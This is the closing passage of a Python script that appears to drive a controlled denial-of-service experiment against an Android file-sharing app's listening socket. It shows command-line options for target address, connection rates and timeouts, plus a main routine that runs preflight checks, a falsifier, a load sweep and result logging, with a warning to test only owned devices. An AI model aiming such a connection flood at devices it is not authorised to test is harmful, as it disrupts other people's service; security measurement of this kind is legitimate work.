    p.add_argument("--transport", choices=("auto", "direct", "adb"),
                   default="auto",
                   help="how the load reaches the listening socket. Default: "
                        "auto, which tries the handset's own Wi-Fi address "
                        "and falls back to an adb forward. Use direct to "
                        "insist on the network path, which is the one the "
                        "attack model assumes; use adb to insist on the cable, "
                        "which removes the network as a variable but shares "
                        "the channel with the sampler.")
    p.add_argument("--target", default=None,
                   help="reach the handset at an explicit HOST:PORT, for "
                        "example 192.168.1.44:34339 or "
                        "[fe80::1%%awdl0]:34339. Default: unset, and the "
                        "transport is discovered. Set it when the handset is "
                        "off the local subnet, or to aim at an address the "
                        "discovery would not find, such as a link-local IPv6 "
                        "address with a scope.")
    p.add_argument("--outdir", default=None,
                   help="parent directory for the timestamped results "
                        "directory. Default: alongside this script. Change it "
                        "to keep a series of runs together, or when the "
                        "script lives on a read-only path.")
    p.add_argument("--connect-timeout", type=float,
                   default=DEFAULT_CONNECT_TIMEOUT_S,
                   help="seconds after which a pending TCP connect is counted "
                        "as a timeout rather than a success. Default: %.0f. "
                        "Lower it to make the sweep declare failure sooner on "
                        "a fast link; raise it on a congested one, at the cost "
                        "of holding more local file descriptors open."
                        % DEFAULT_CONNECT_TIMEOUT_S)
    p.add_argument("--eof-grace", type=float, default=DEFAULT_EOF_GRACE_S,
                   help="seconds to keep watching a connected socket for an "
                        "immediate close by the far end. Default: %.2f. Set 0 "
                        "to close the instant the handshake completes, which "
                        "makes the sweep cheaper but blind to the difference "
                        "between a refusal and a service."
                        % DEFAULT_EOF_GRACE_S)
    p.add_argument("--max-inflight", type=int, default=DEFAULT_MAX_INFLIGHT,
                   help="cap on connections pending simultaneously from this "
                        "host. Default: %d. This is a local safety valve, not "
                        "a property of the experiment: a load generator that "
                        "exhausts its own file descriptors reports a handset "
                        "failure that never happened. Raise it only after "
                        "raising the file-descriptor limit."
                        % DEFAULT_MAX_INFLIGHT)
    p.add_argument("--probe-interval", type=float,
                   default=DEFAULT_PROBE_INTERVAL_S,
                   help="seconds between runs of the well-behaved TLS probe "
                        "that stands in for a legitimate client, which is how "
                        "H3 is measured. Default: %.0f. Lower it for finer "
                        "resolution on when service stalls, at the cost of "
                        "adding the probe's own load to the sweep."
                        % DEFAULT_PROBE_INTERVAL_S)
    p.add_argument("--probe-timeout", type=float,
                   default=DEFAULT_PROBE_TIMEOUT_S,
                   help="seconds the probe waits for a first byte before "
                        "recording a stall. Default: %.0f. It must exceed the "
                        "time a single key generation takes, or every probe "
                        "records a stall whether or not the queue is backed "
                        "up." % DEFAULT_PROBE_TIMEOUT_S)
    p.add_argument("--retry-wait", type=float, default=30.0,
                   help="seconds to wait before the falsifier retries when "
                        "there is no terminal to prompt at. Default: 30, which "
                        "gives the operator time to arm receiving on the "
                        "handset. Set 0 in an automated run, where nobody is "
                        "there to act on the prompt.")
    p.add_argument("--no-zip", action="store_true",
                   help="leave the results directory unzipped. Default: off, "
                        "the directory is zipped. Use it when the results are "
                        "going to be read in place rather than transported.")
    p.add_argument("--verbose", action="store_true",
                   help="echo every adb command as it is issued. Default: off. "
                        "Use it when diagnosing why a read of the handset is "
                        "failing; it makes the transcript considerably "
                        "longer.")
    return p


def raise_fd_limit():
    """A load generator that runs out of laptop file descriptors would report a
    phone failure that never happened. Raise the soft limit as far as the hard
    limit allows and say what we ended up with."""
    try:
        import resource
        soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
        want = min(hard if hard > 0 else 8192, 8192)
        if soft < want:
            resource.setrlimit(resource.RLIMIT_NOFILE, (want, hard))
            soft = want
        return soft
    except Exception as exc:
        return "unknown (%s)" % exc


def main(argv=None):
    """Run the experiment: preflight, falsifier, baseline, sweep, conclusion.

    Args:
        argv: argument list to parse. Default None, meaning ``sys.argv``.

    Returns:
        A process exit status: EXIT_OK for a completed run, EXIT_PREFLIGHT
        where adb, the device or the package is missing, EXIT_FALSIFIED where
        preflight succeeded but nothing is listening, and EXIT_INTERRUPTED
        where the handset disappeared or the operator pressed Ctrl-C. Every
        path still writes the output directory and its summary.
    """
    args = build_parser().parse_args(argv)

    if args.self_test:
        return self_test()

    if sys.version_info < (3, 7):
        sys.stderr.write("This script needs Python 3.7 or newer. You have %s.\n"
                         % sys.version.split()[0])
        return EXIT_PREFLIGHT

    # Parse the rates override early so a typo fails before the phone is
    # touched. Note the "is not None" rather than a truth test: --rates ""
    # is a mistake the operator should hear about, not a silent fall back to
    # the defaults and eight unexpected minutes of load.
    if args.rates is not None:
        try:
            args.rates = [float(x) if "." in x else int(x)
                          for x in args.rates.replace(" ", "").split(",") if x]
        except ValueError:
            sys.stderr.write("--rates must be a comma separated list of numbers, "
                             "for example --rates 1,2,4,8\n")
            return EXIT_PREFLIGHT
        if not args.rates:
            sys.stderr.write("--rates was empty. Give it a list, for example "
                             "--rates 1,2,4,8, or leave it off entirely to use the "
                             "default %s.\n" % ",".join(str(r) for r in DEFAULT_RATES))
            return EXIT_PREFLIGHT
        bad = [r for r in args.rates if r <= 0]
        if bad:
            sys.stderr.write("--rates must all be greater than zero; got %s.\n"
                             % ", ".join(str(b) for b in bad))
            return EXIT_PREFLIGHT
    else:
        args.rates = list(DEFAULT_RATES)

    for name, value in (("--duration", args.duration), ("--baseline", args.baseline),
                        ("--probe-interval", args.probe_interval),
                        ("--probe-timeout", args.probe_timeout),
                        ("--sample-hz", args.sample_hz),
                        ("--connect-timeout", args.connect_timeout)):
        if value <= 0:
            sys.stderr.write("%s must be greater than zero; got %s.\n" % (name, value))
            return EXIT_PREFLIGHT
    if args.recovery < 0:
        sys.stderr.write("--recovery cannot be negative; got %s.\n" % args.recovery)
        return EXIT_PREFLIGHT

    # --- output directory and transcript, before anything can go wrong -----
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    base = args.outdir or os.path.join(os.path.dirname(os.path.abspath(__file__)), "results")
    outdir = os.path.join(base, "mosey_dos_%s" % stamp)
    # This happens before the transcript exists, so a directory we cannot write
    # to used to produce a bare traceback and no output at all. Fall back to the
    # home directory instead, and say so.
    try:
        os.makedirs(outdir, exist_ok=True)
    except OSError as exc:
        fallback = os.path.join(os.path.expanduser("~"), "mosey_results",
                                "mosey_dos_%s" % stamp)
        sys.stderr.write("Could not write results next to the script (%s).\n" % exc)
        sys.stderr.write("Writing them to %s instead.\n\n" % fallback)
        outdir = fallback
        os.makedirs(outdir, exist_ok=True)
    transcript_path = os.path.join(outdir, "transcript.log")
    tfh = open(transcript_path, "w", encoding="utf-8")
    lock = threading.Lock()
    real_stdout, real_stderr = sys.stdout, sys.stderr
    sys.stdout = Tee(real_stdout, tfh, lock, "out")
    sys.stderr = Tee(real_stderr, tfh, lock, "err")
    args.started_iso = datetime.now().strftime("%Y-%m-%d %H:%M:%S %z")

    exit_code = EXIT_OK
    transport = None
    adb = Adb(serial=args.serial, verbose=args.verbose)
    info = None
    listener = None
    summary_rows = []
    notes = []
    aborted = None
    stop_kind = None      # "preflight", "falsified" or "transport", see write_outputs
    stop_reason = None

    try:
        print("MOSEY ACCEPT-PATH DENIAL OF SERVICE EXPERIMENT")
        print("=" * 78)
        print("Started       : %s" % args.started_iso)
        print("Output goes to: %s" % outdir)
        print("Python        : %s" % sys.version.split()[0])
        print("Host          : %s" % sys.platform)
        print("fd soft limit : %s" % raise_fd_limit())
        print("")
        print("What this measures, in one paragraph. Mosey generates a fresh RSA-2048")
        print("key for every TCP connection it accepts, on the accept path itself, in a")
        print("single-threaded NIO selector loop (Lctn;->c instruction 72 calls Lbqy;->b,")
        print("whose instructions 7 to 13 are getInstance/initialize(2048)/generateKeyPair),")
        print("before any byte is read from the socket and before the user has consented.")
        print("KeyDroid (PoPETs 2026) measured that key generation at %.2f s on a Pixel 8,"
              % KEYDROID_RSA2048_SECONDS)
        print("which predicts a hard ceiling of about %.1f connections per second."
              % PREDICTED_CAPACITY_CPS)
        print("The claim under test is that the resulting failure is head-of-line blocking")
        print("and not CPU exhaustion: one thread pinned, other cores idle, and legitimate")
        print("transfers stalling behind a queue.")
        print("")
        print("Only run this against a device you own or are authorised to test.")

        if not args.dry_run:
            total = (args.baseline + len(args.rates) * (args.duration + args.recovery))
            print("")
            print("Estimated run time: %d minutes %d seconds. Leave it alone until it finishes."
                  % (int(total // 60), int(total % 60)))

        # ---- stage 1 -------------------------------------------------------
        info, why = preflight(adb, args.package)
        if info is None:
            print("")
            print("Preflight failed: %s. Nothing was measured." % why)
            exit_code = EXIT_PREFLIGHT
            stop_kind, stop_reason = "preflight", why
        else:
            # ---- stage 2, the falsifier ------------------------------------
            listener = stage_falsifier(adb, args.package, info, args.retry_wait)
            if not listener.get("found"):
                print("")
                hr("=")
                print("STOPPING. There is no listening socket belonging to %s." % args.package)
                hr("=")
                print("")
                print("This is a clean, reportable result rather than a failure of the script.")
                print("Two readings are possible and the log distinguishes them:")
                print("")
                print("  (a) Quick Share receiving was never switched on, in which case the")
                print("      listener simply does not exist yet. Switch it on and rerun.")
                print("  (b) Receiving WAS on and there is still no socket, in which case this")
                print("      build does not expose the accept path that Lctn;->c and Lbqy;->b")
                print("      predicted, and the vulnerability does not reproduce here. That is")
                print("      worth reporting exactly as it stands.")
                print("")
                print("No load was offered. The phone was not touched beyond reading /proc.")
                stop_kind = "falsified"
                stop_reason = ("No listening TCP socket could be attributed to %s, with or "
                               "without root, after one retry." % args.package)
                exit_code = EXIT_FALSIFIED
            elif args.dry_run:
                print("")
                hr("=")
                print("DRY RUN COMPLETE. Preflight and the falsifier both ran; no load was sent.")
                hr("=")
            else:
                # ---- stage 3, transport -----------------------------------
                transport = setup_transport(adb, listener["port"], args.transport, args.target)
                if transport is None:
                    stop_kind = "transport"
                    stop_reason = ("no usable path from this laptop to the phone's port "
                                   "(no direct route, and adb forward could not be set up)")
                    exit_code = EXIT_PREFLIGHT
                else:
                    # ---- stages 4 and 5 ------------------------------------
                    summary_rows, notes, aborted, csv_path = run_experiment(
                        adb, args, info, listener, transport, outdir)
                    if aborted:
                        exit_code = EXIT_INTERRUPTED

    except AdbMissing as exc:
        print("")
        print("FAIL: %s" % exc)
        stop_kind, stop_reason = "preflight", str(exc)
        exit_code = EXIT_PREFLIGHT
    except DeviceLost as exc:
        print("")
        print("FAIL: the phone stopped answering before the experiment could start: %s" % exc)
        print("Check the cable, unlock the screen, and run the script again.")
        stop_kind, stop_reason = "preflight", "the phone stopped answering: %s" % exc
        exit_code = EXIT_INTERRUPTED
    except KeyboardInterrupt:
        print("")
        print("Interrupted before the sweep completed.")
        aborted = "interrupted by the operator"
        exit_code = EXIT_INTERRUPTED
    except Exception:
        print("")
        print("UNEXPECTED ERROR. The traceback below is also in the transcript.")
        traceback.print_exc(file=sys.stderr)
        aborted = "unexpected error, see the traceback in the transcript"
        exit_code = 1
    finally:
        # ---- stage 6, always write everything out -------------------------
        try:
            if transport:
                transport.close()
        except Exception:
            pass
        section("STAGE 6 of 6: OUTPUT")
        try:
            sum_path, con_path, one_line, verdict = write_outputs(
                outdir, info, listener, transport, args, summary_rows, notes,
                aborted, dry_run=args.dry_run, stop_kind=stop_kind,
                stop_reason=stop_reason)
            print("Files written to %s" % outdir)
            # Only advertise files that are actually there. A run that stopped at
            # preflight has no CSV, and telling the operator to look for one that
            # does not exist is exactly the sort of thing that wastes an afternoon.
            descriptions = [
                ("transcript.log", "everything that was printed, with timestamps"),
                ("samples.csv", "one row per second: per-thread CPU, accept queue, "
                                "battery, temperature, connection counters"),
                ("summary_table.txt", "device details, one row per offered rate, "
                                      "and the conclusion"),
                ("conclusion.txt", "the conclusion on its own, in plain English"),
            ]
            for name, desc in descriptions:
                if os.path.exists(os.path.join(outdir, name)):
                    print("  %-19s %s" % (name, desc))
            if os.path.exists(os.path.join(outdir, "samples.csv")):
                print("")
                print("There is no plot. samples.csv opens in any spreadsheet; plot t_rel_s")
                print("against top1_cpu_pct and accept_queue if you want the picture.")
        except Exception:
            print("Could not write the summary files:")
            traceback.print_exc(file=sys.stderr)
            one_line = "RUN FAILED: could not write the summary files, see transcript.log"

        zip_path = None
        if not args.no_zip:
            try:
                sys.stdout.flush()
                tfh.flush()
                zip_path = zip_outputs(outdir)
            except Exception:
                print("Could not create the zip archive:")
                traceback.print_exc(file=sys.stderr)

        print("")
        hr("=")
        print(one_line)
        if zip_path:
            print("Keep this one file with the run record: %s" % zip_path)
        hr("=")

        # Restore the real streams, then repeat the one-liner so it is the very
        # last thing on the terminal even if the console scrolled.
        sys.stdout.flush()
        sys.stderr.flush()
        sys.stdout, sys.stderr = real_stdout, real_stderr
        try:
            tfh.close()
        except Exception:
            pass
        if zip_path:
            # The zip was made before the transcript was closed, so refresh it
            # to include the final lines.
            try:
                zip_path = zip_outputs(outdir)
            except Exception:
                pass

    return exit_code


if __name__ == "__main__":
    sys.exit(main())
